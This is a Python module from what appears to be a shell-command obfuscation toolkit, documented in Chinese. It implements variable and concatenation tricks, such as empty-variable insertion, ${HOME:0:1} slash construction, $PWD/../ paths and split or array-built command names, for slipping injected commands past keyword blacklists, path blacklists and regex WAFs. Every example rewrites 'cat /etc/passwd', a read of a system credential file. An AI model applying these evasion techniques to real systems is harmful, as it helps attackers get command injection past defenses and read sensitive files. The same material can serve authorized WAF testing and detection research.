"""Category E — variable and concatenation techniques."""

from __future__ import annotations

import re

from .base import ObfuscationError, Obfuscator
from .helpers import (
    ALL_SHELLS,
    ensure_no_heredoc,
    find_first_command,
    insert_after_unquoted_runs,
    insert_into_first_command_word,
    is_path_word,
    lex_shell,
    require_nonempty,
    tokens_to_text,
    transform_safe_words,
)

CATEGORY = "变量与拆分类"


class VarUninitialized(Obfuscator):
    id = "var_unset"
    name = "未初始化变量插入"
    category = CATEGORY
    description = "在每个未加引号的路径分段末尾插入 $u（假设 u 未设置，展开为空）。"
    principle = "空变量展开会消失，不改变拼接结果，却打断 cat、/etc/passwd 等连续签名。"
    example = "cat$u /etc$u/passwd$u"
    shell_compatibility = ALL_SHELLS
    applicable_when = [
        "semicolon_filtered",
        "pipe_filtered",
        "ampersand_filtered",
        "single_quote_filtered",
        "double_quote_filtered",
        "quotes_filtered",
        "backslash_filtered",
        "brace_filtered",
        "dot_filtered",
        "digits_filtered",
        "uppercase_filtered",
        "keyword_blacklist",
        "path_blacklist",
        "length_limit",
        "regex_waf",
    ]
    requires = []
    risk_note = "要求 u 未被赋值；若目标设置了 u，命令语义会改变。$u 的字面量仍可被针对性规则发现。"
    avoid_when = ["dollar_filtered"]
    recommend_ranks = {"length_limit": 9, "semicolon_filtered": 4}

    def obfuscate(self, command: str) -> str:
        require_nonempty(command)
        ensure_no_heredoc(command)
        result = insert_after_unquoted_runs(command, "$u")
        if result == command:
            raise ObfuscationError("没有可插入未初始化变量的未加引号片段。")
        return result


class VarAtEmpty(Obfuscator):
    id = "var_at_empty"
    name = "$@ 空参数插入"
    category = CATEGORY
    description = "在首个命令词的第一个字符后插入 $@；无位置参数时展开为空。"
    principle = "$@ 无参数时产生零个字段，与相邻字面量拼接成原命令名。"
    example = "c$@at /etc/passwd"
    shell_compatibility = ALL_SHELLS
    applicable_when = [
        "semicolon_filtered",
        "pipe_filtered",
        "ampersand_filtered",
        "single_quote_filtered",
        "double_quote_filtered",
        "quotes_filtered",
        "backslash_filtered",
        "brace_filtered",
        "dot_filtered",
        "digits_filtered",
        "uppercase_filtered",
        "keyword_blacklist",
        "command_blacklist",
        "length_limit",
        "regex_waf",
    ]
    requires = []
    risk_note = "依赖当前 Shell 没有位置参数；在函数/脚本中传入参数时语义改变。只变换命令词。"
    avoid_when = ["dollar_filtered"]

    def obfuscate(self, command: str) -> str:
        require_nonempty(command)
        return insert_into_first_command_word(command, "$@")


class VarStarEmpty(Obfuscator):
    id = "var_star_empty"
    name = "$* 空参数插入"
    category = CATEGORY
    description = "在首个命令词的第一个字符后插入 $*；无位置参数时展开为空。"
    principle = "与 $@ 类似，但 $* 未加引号同样在无位置参数时消失。"
    example = "c$*at /etc/passwd"
    shell_compatibility = ALL_SHELLS
    applicable_when = [
        "semicolon_filtered",
        "pipe_filtered",
        "ampersand_filtered",
        "single_quote_filtered",
        "double_quote_filtered",
        "quotes_filtered",
        "backslash_filtered",
        "brace_filtered",
        "dot_filtered",
        "digits_filtered",
        "uppercase_filtered",
        "keyword_blacklist",
        "command_blacklist",
        "length_limit",
        "regex_waf",
    ]
    requires = []
    risk_note = "依赖没有位置参数；设置了位置参数时会插入额外单词。"
    avoid_when = ["dollar_filtered"]

    def obfuscate(self, command: str) -> str:
        require_nonempty(command)
        return insert_into_first_command_word(command, "$*")


class VarBraceEmpty(Obfuscator):
    id = "var_brace_empty"
    name = "${x} 空变量插入"
    category = CATEGORY
    description = "在首个命令词中插入 ${x}；假设 x 未定义。"
    principle = "花括号形式在未定义时展开为空，比 $u 更难与相邻字符混淆。"
    example = "c${x}at /etc/passwd"
    shell_compatibility = ALL_SHELLS
    applicable_when = [
        "semicolon_filtered",
        "pipe_filtered",
        "ampersand_filtered",
        "single_quote_filtered",
        "double_quote_filtered",
        "quotes_filtered",
        "backslash_filtered",
        "dot_filtered",
        "digits_filtered",
        "uppercase_filtered",
        "keyword_blacklist",
        "command_blacklist",
        "length_limit",
        "regex_waf",
    ]
    requires = []
    risk_note = "依赖 x 未定义；名称 x 过短，可能与目标环境已有变量冲突。"
    avoid_when = ["dollar_filtered", "brace_filtered"]

    def obfuscate(self, command: str) -> str:
        require_nonempty(command)
        return insert_into_first_command_word(command, "${x}")


class VarSlicePath(Obfuscator):
    id = "var_slice_path"
    name = "变量切片构造 /"
    category = CATEGORY
    description = "把绝对路径中的每个 / 替换为 ${HOME:0:1}（HOME 首字符）。"
    principle = "用参数子串展开运行时构造斜杠，输出中不再有路径分隔符 /。"
    example = "cat ${HOME:0:1}etc${HOME:0:1}passwd"
    shell_compatibility = ["bash", "zsh"]
    applicable_when = [
        "semicolon_filtered",
        "pipe_filtered",
        "ampersand_filtered",
        "single_quote_filtered",
        "double_quote_filtered",
        "quotes_filtered",
        "backslash_filtered",
        "slash_filtered",
        "dot_filtered",
        "keyword_blacklist",
        "path_blacklist",
        "regex_waf",
    ]
    requires = []
    risk_note = "要求 HOME 以 / 开头且支持 ${var:offset:length}（Bash/Zsh，dash 不支持）；否则构造出的路径错误。只变换绝对路径裸词。"
    avoid_when = ["dollar_filtered", "brace_filtered", "digits_filtered", "uppercase_filtered"]
    recommend_ranks = {"slash_filtered": 1, "path_blacklist": 4}

    def obfuscate(self, command: str) -> str:
        require_nonempty(command)
        ensure_no_heredoc(command)
        tokens = lex_shell(command)
        changed = False
        # Allow glob characters here so this step composes after glob_qmark:
        # parameter expansion happens before pathname expansion, so
        # ${HOME:0:1}etc${HOME:0:1}pass?d still expands to /etc/passwd.
        path_with_glob = re.compile(r"^/[A-Za-z0-9_./?*\[\]!@%+,:^-]+$")
        for token in tokens:
            if token.kind != "word":
                continue
            word = token.text
            if not path_with_glob.fullmatch(word):
                continue
            if word.startswith(("/dev/tcp/", "/dev/udp/")) or "://" in word:
                continue
            token.text = word.replace("/", "${HOME:0:1}")
            changed = True
        if not changed:
            raise ObfuscationError("未找到以 / 开头的绝对路径裸词（如 /etc/passwd）。")
        return tokens_to_text(tokens)


class VarEnvPwdParent(Obfuscator):
    id = "var_pwd_parent"
    name = "环境变量相对路径拼接"
    category = CATEGORY
    description = "把绝对路径开头的 / 改为 $PWD/../，例如 /etc/passwd → $PWD/../etc/passwd。"
    principle = "利用已有 PWD 环境变量构造「当前目录的上一级」路径，隐藏绝对路径字面量。"
    example = "cat $PWD/../etc/passwd"
    shell_compatibility = ALL_SHELLS
    applicable_when = [
        "semicolon_filtered",
        "pipe_filtered",
        "ampersand_filtered",
        "single_quote_filtered",
        "double_quote_filtered",
        "quotes_filtered",
        "backslash_filtered",
        "brace_filtered",
        "keyword_blacklist",
        "path_blacklist",
        "regex_waf",
    ]
    requires = []
    risk_note = "只有当 PWD 是根目录的直接子目录（如 /root、/tmp）且之后没有 cd 时，$PWD/../ 才等于 /；否则路径错误。"
    avoid_when = ["dollar_filtered", "dot_filtered", "uppercase_filtered"]
    recommend_ranks = {"path_blacklist": 6}

    def obfuscate(self, command: str) -> str:
        require_nonempty(command)
        changed = False

        def transform(word: str) -> str:
            nonlocal changed
            if not word.startswith("/") or not is_path_word(word):
                return word
            changed = True
            return "$PWD/../" + word[1:]

        result = transform_safe_words(command, transform)
        if not changed:
            raise ObfuscationError("未找到以 / 开头的绝对路径裸词。")
        return result


class VarConcatCommand(Obfuscator):
    id = "var_concat_command"
    name = "变量保存命令后执行"
    category = CATEGORY
    description = "把首个命令词存入 _ev_cmd，再用 $_ev_cmd 执行，例如 _ev_cmd=cat;$_ev_cmd /etc/passwd。"
    principle = "命令名在运行时从变量取得，改变解析位置与字面排列。"
    example = "_ev_cmd=cat;$_ev_cmd /etc/passwd"
    shell_compatibility = ALL_SHELLS
    applicable_when = [
        "pipe_filtered",
        "ampersand_filtered",
        "single_quote_filtered",
        "double_quote_filtered",
        "quotes_filtered",
        "backslash_filtered",
        "brace_filtered",
        "dot_filtered",
        "digits_filtered",
        "command_blacklist",
        "regex_waf",
    ]
    requires = []
    risk_note = "使用分号与 $ 变量；赋值中仍有明文命令词，不适用于只查明文关键字的规则。静默修改当前 Shell 的 _ev_cmd 变量。可接在 tr 等生成运行时命令词的技术之后。"
    avoid_when = ["semicolon_filtered", "dollar_filtered", "lowercase_filtered", "uppercase_filtered"]

    def obfuscate(self, command: str) -> str:
        require_nonempty(command)
        tokens, index, word = find_first_command(command, allow_expansions=True)
        tokens[index].text = "$_ev_cmd"
        return f"_ev_cmd={word};" + tokens_to_text(tokens)


class VarStringConcat(Obfuscator):
    id = "var_string_concat"
    name = "字符串拼接赋值"
    category = CATEGORY
    description = "把首个命令词拆成两段存入 _ev_a/_ev_b，再用 $_ev_a$_ev_b 执行。"
    principle = "运行时字符串拼接恢复原命令名，避免连续命令名或路径出现在输入中。"
    example = "_ev_a=ca;_ev_b=t;$_ev_a$_ev_b /etc/passwd"
    shell_compatibility = ALL_SHELLS
    applicable_when = [
        "pipe_filtered",
        "ampersand_filtered",
        "single_quote_filtered",
        "double_quote_filtered",
        "quotes_filtered",
        "backslash_filtered",
        "brace_filtered",
        "dot_filtered",
        "digits_filtered",
        "uppercase_filtered",
        "keyword_blacklist",
        "command_blacklist",
        "regex_waf",
    ]
    requires = []
    risk_note = "使用分号与 $ 变量；不适用于含引号/变量的命令词，且会让出当前 Shell 的 _ev_a/_ev_b 变量。"
    avoid_when = ["semicolon_filtered", "dollar_filtered"]
    recommend_ranks = {"single_quote_filtered": 3}

    def obfuscate(self, command: str) -> str:
        require_nonempty(command)
        tokens, index, word = find_first_command(command)
        if len(word) < 2:
            raise ObfuscationError("命令词太短，无法拆成两段。")
        middle = (len(word) + 1) // 2
        first, second = word[:middle], word[middle:]
        tokens[index].text = "$_ev_a$_ev_b"
        return f"_ev_a={first};_ev_b={second};" + tokens_to_text(tokens)


class VarArrayPrintf(Obfuscator):
    id = "var_array_printf"
    name = "数组 + printf 拼接"
    category = CATEGORY
    description = "把命令词逐字符放入 Bash 数组，用 printf -v 拼回变量后执行。"
    principle = "数组元素与 ${arr[@]} 展开分散命令名，printf 将各元素无分隔拼接。"
    example = "_ev_arr=(c a t);printf -v _ev_cmd %s \"${_ev_arr[@]}\";$_ev_cmd /etc/passwd"
    shell_compatibility = ["bash"]
    applicable_when = [
        "ampersand_filtered",
        "backslash_filtered",
        "keyword_blacklist",
        "command_blacklist",
        "regex_waf",
    ]
    requires = []
    risk_note = "仅 Bash；使用数组、printf -v、分号、双引号与 ${...}。包含空格，需与空格绕过技术组合。"
    avoid_when = ["semicolon_filtered", "dollar_filtered", "brace_filtered", "double_quote_filtered", "quotes_filtered"]
    recommend_ranks = {"quotes_filtered": 3}

    def obfuscate(self, command: str) -> str:
        require_nonempty(command)
        tokens, index, word = find_first_command(command)
        elements = " ".join(word)
        tokens[index].text = "$_ev_cmd"
        prefix = f'_ev_arr=({elements});printf -v _ev_cmd %s "${{_ev_arr[@]}}";'
        return prefix + tokens_to_text(tokens)
